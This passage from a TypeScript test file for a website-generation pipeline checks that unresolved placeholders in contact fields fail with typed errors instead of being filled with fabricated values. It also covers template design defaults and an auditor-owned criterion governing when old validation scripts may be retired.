  for (const name of [...keys, ...placeholders, DOMAIN_SPEC_INPUT_OWNER])
    assert.ok(error.message.includes(name), `${name} is not named in: ${error.message}`);
  return true;
}

void test('E14 negative (fabricated value): an unresolved contact or licence input is a typed failure naming its owner, not the literal "Unknown" (closed finding C11-L7-F03)', async () => {
  const flag = {
    key: "identity.contact.phone",
    value: "{{PHONE_PLACEHOLDER}}",
    severity: "warning",
  };
  const { run } = resolveFlags([flag]);
  await assert.rejects(run, (error) =>
    assertUnresolvedInput(error, [flag.key], ["{{PHONE_PLACEHOLDER}}"]),
  );
  assert.equal(flag.value, "{{PHONE_PLACEHOLDER}}", "no value is written in the input's place");
});

void test("E14 negative (fabricated value, any placeholder shape and severity): an embedded or unconventional {{...}} placeholder, and an error-severity one, is a typed failure listing every placeholder (C11-L7-F03, audit F03-A1, CTO decision)", async () => {
  for (const [value, placeholders] of [
    ["{{PHONE_PLACEHOLDER}} ext. 2", ["{{PHONE_PLACEHOLDER}}"]],
    ["Call {{PHONE_PLACEHOLDER}}", ["{{PHONE_PLACEHOLDER}}"]],
    ["{{ PHONE_PLACEHOLDER }}", ["{{ PHONE_PLACEHOLDER }}"]],
    ["{{LEAD_FORM_ACTION}}", ["{{LEAD_FORM_ACTION}}"]],
    ["{{STREET}}, {{CITY}}", ["{{STREET}}", "{{CITY}}"]],
  ] as const)
    for (const severity of ["warning", "info", "error"]) {
      const { run } = resolveFlags([{ key: "identity.contact.address", value, severity }]);
      await assert.rejects(run, (error) =>
        assertUnresolvedInput(error, ["identity.contact.address"], [...placeholders]),
      );
    }
  const { run } = resolveFlags([
    { key: "identity.contact.phone", value: "{{PHONE_PLACEHOLDER}}", severity: "warning" },
    { key: "conversion.lead_capture.form_action", value: "{{FORM}}", severity: "error" },
  ]);
  await assert.rejects(run, (error) =>
    assertUnresolvedInput(
      error,
      ["identity.contact.phone", "conversion.lead_capture.form_action"],
      ["{{PHONE_PLACEHOLDER}}", "{{FORM}}"],
    ),
  );
});

void test("E14 positive (declared gap): a flag declared unresolved, or a resolved value, is not a placeholder; an error-severity declared gap stays advisory and marks the build not-publish-safe (C11-L7-F03)", async () => {
  const { ctx, run } = resolveFlags([
    { key: "seo_contract.contact_form.embed_url", value: "unresolved", severity: "warning" },
    { key: "conversion.lead_capture.form_action", value: "unresolved", severity: "error" },
    { key: "identity.contact.phone", value: "+1 555 0100", severity: "warning" },
  ]);
  await run();
  assert.deepEqual(ctx.unresolvedErrorFlags, ["conversion.lead_capture.form_action"]);
});

void test("E14 negative (unauthorized default): a reusable template substitutes no literal for a missing client design input (open finding C11-L7-F06)", {
  todo: "C11-L7-F06: templates/sce-gdr-01/src/layouts/Base.astro.template:18-22 defaults a missing palette to fixed colours; sce-gdr-01 is forbidden to this campaign, so L3 must not carry it into templates/sce-gdr-02",
}, () => {
  const offenders: string[] = [];
  const templates = join(ROOT, "templates");
  const walk = (dir: string): void => {
    for (const entry of readdirSync(dir, { withFileTypes: true })) {
      const path = join(dir, entry.name);
      if (entry.isDirectory()) walk(path);
      else if (
        /\b(palette|fonts?|typography|design)\b[\w.?[\]'"]*\s*\?\?\s*['"]/.test(
          readFileSync(path, "utf8"),
        )
      )
        offenders.push(path.slice(ROOT.length + 1));
    }
  };
  walk(templates);
  assert.deepEqual(offenders, []);
});

// E14 "local workaround" witness, split under [M5-A17] (decision M5D-6). Authored by the M5 auditor at
// the CTO's direction (CTO DIRECTIVE to #450): the role gate refuses builder edits to this file while it
// carries the auditor's AUDIT-D1 criterion.
// (1) Retired by M5-F02B: run-disposable-site-factory-e2e.ts is gone and is no recorded bypass.
void test("E14 negative (local workaround, retired): run-disposable-site-factory-e2e.ts is absent and is no recorded realization bypass (M5-F02B, M5D-6)", () => {
  const retired = "scripts/run-disposable-site-factory-e2e.ts";
  assert.equal(existsSync(join(ROOT, retired)), false, `${retired} is retired (D-23, M5-F02B)`);
  assert.equal(RECORDED_REALIZER_BYPASSES.has(retired), false, `${retired} is no recorded bypass`);
  const { findings, open } = realizerEntryFindings(ROOT);
  assert.deepEqual(findings, [], "no unrecorded realization entry point");
  assert.deepEqual(
    open.filter((line) => line.startsWith(`${retired}:`)),
    [],
    `${retired} is not reported as an open bypass`,
  );
});

// (2) Closed by M5-RET-ASM (CTO answer M5-A22): validate-site-factory.ts is retired and
// RECORDED_REALIZER_BYPASSES is empty. Flipped from todo to an executing witness by the auditor.
void test("E14 negative (local workaround, open): validate-site-factory.ts fabricates content and realizes a site outside the plan (open finding C11-L7-F02)", () => {
  const validator = "scripts/validate-site-factory.ts";
  assert.equal(RECORDED_REALIZER_BYPASSES.size, 0, "no realization bypass is tolerated");
  assert.equal(existsSync(join(ROOT, validator)), false, `${validator} is retired`);
});

// AUDIT-D1 BEGIN: audit-contributed correctness criterion (L9-AUDIT-001), contributed by the M5
// auditor at Quantum-L9/website-bot#450@8ac84af. The producer resolves it by changing the candidate
// (merging the replacements and closing the open gap) until it passes; it is never weakened,
// skipped or deleted.
//
// Finding D1: D-23 retires scripts/validate-site-factory.ts and the CI steps that ran it only after
// every assertion it makes on a pull request is in the PR-required path. This branch deletes both
// scripts and both pull-request CI steps and records C11-L7-F02 closed, but at its head the
// replacement file tests/unit/c11-f02-assertion-move.test.ts is absent, make test-fast does not run
// it, and the F02 obligation map is not in the record; the lane spec also records F02-V2b (the
// resolved COPY design branch) as an open blocking gap. Retiring here loses those assertions.
//
// Revision (auditor, at #450@e70b0c5, decision M5D-6): the lane was narrowed to retire only
// run-disposable-site-factory-e2e.ts, which makes no pull-request assertion; validate-site-factory.ts,
// site:validate, site:validate:build and their two pull-request CI steps are kept. D-23 binds an open
// gap only to a retirement of the validator, so the open-gap condition applies exactly while any of
// those is retired. The replacement-file, make test-fast and title conditions stay unconditional.
//
// Second revision (auditor, CTO direction for M5D-6): while the validator is kept its map rows stay
// owned and open, never silently dropped. Every row F02-V0 to F02-V8 and F02-V2b stays in the map,
// and every row without a replacement carries a typed code and a named owner.
const AUDIT_D1_REPLACEMENT = "tests/unit/c11-f02-assertion-move.test.ts";
const AUDIT_D1_RECORD = "docs/campaigns/campaign-11-sce-gdr-02/enforcement/findings/C11-L7-F02.md";

void test("AUDIT-D1 (#450@8ac84af): the F02 scripts retire only with every replacement in make test-fast and no open gap in the obligation map", () => {
  const replacementPath = join(ROOT, AUDIT_D1_REPLACEMENT);
  assert.ok(existsSync(replacementPath), `${AUDIT_D1_REPLACEMENT} is in the tree`);
  const makefile = readFileSync(join(ROOT, "Repo.mk"), "utf-8");
  const start = makefile.indexOf("\nrepo-test-fast:");
  assert.ok(start >= 0, "Repo.mk defines repo-test-fast");
  const rest = makefile.slice(start + 1);
  const next = rest.slice(1).search(/\n[A-Za-z0-9_.-]+:/);
  const recipe = next < 0 ? rest : rest.slice(0, next + 1);
  assert.ok(recipe.includes(AUDIT_D1_REPLACEMENT), "make test-fast runs the replacement tests");

  const rows = readFileSync(join(ROOT, AUDIT_D1_RECORD), "utf-8")
    .split("\n")
    .filter((line) => /^\|\s*F02-[A-Za-z0-9]+\s*\|/.test(line))
    .map((line) => line.split("|").map((cell) => cell.trim()));
  assert.ok(rows.length > 0, "the F02 record carries the obligation map");
  const ids = new Set(rows.map((cells) => cells[1]));
  const required = [
    "F02-V0",
    "F02-V1",
    "F02-V2",
    "F02-V2b",
    "F02-V3",
    "F02-V4",
    "F02-V5",
    "F02-V6",
  ];
  required.push("F02-V7", "F02-V8");
  assert.deepEqual(
    required.filter((id) => !ids.has(id)),
    [],
    "no obligation-map row is dropped",
  );
  const replacement = readFileSync(replacementPath, "utf-8");
  const pkg = JSON.parse(readFileSync(join(ROOT, "package.json"), "utf-8")) as {
    scripts?: Record<string, string>;
  };
  const workflow = (name: string) =>
    readFileSync(join(ROOT, ".github", "workflows", name), "utf-8");
  const kept = {
    "scripts/validate-site-factory.ts": existsSync(join(ROOT, "scripts/validate-site-factory.ts")),
    "package.json site:validate": Boolean(pkg.scripts?.["site:validate"]),
    "package.json site:validate:build": Boolean(pkg.scripts?.["site:validate:build"]),
    "build-and-validate.yml runs site:validate": /npm run site:validate\b(?!:)/.test(
      workflow("build-and-validate.yml"),
    ),
    "ci.yml runs site:validate:build": /npm run site:validate:build\b/.test(workflow("ci.yml")),
  };
  const retired = Object.entries(kept)
    .filter(([, present]) => !present)
    .map(([what]) => what);
  const problems: string[] = [];
  for (const cells of rows) {
    const [id = "", , cell = ""] = cells.slice(1);
    if (/^none\b/i.test(cell)) {
      const codes = cell.match(/\b[A-Z][A-Z0-9]*(?:_[A-Z0-9]+)+\b/g) ?? [];
      if (codes.length === 0 || !/\bowner\b/i.test(cell))
        problems.push(`${id}: a row without a replacement must carry a typed code and an owner`);
      const open = codes.filter((code) => code !== "RETIRED_WITH_SCRIPT");
      if (open.length > 0 && retired.length > 0)
        problems.push(`${id}: open gap ${open.join(", ")} while retired: ${retired.join(", ")}`);
      continue;
    }
    for (const match of cell.matchAll(/"([^"]+)"/g))
      if (!replacement.includes(match[1] ?? ""))
        problems.push(`${id}: replacement "${match[1]}" is not in ${AUDIT_D1_REPLACEMENT}`);
  }
  assert.deepEqual(problems, [], "every obligation-map row is replaced in make test-fast");
});
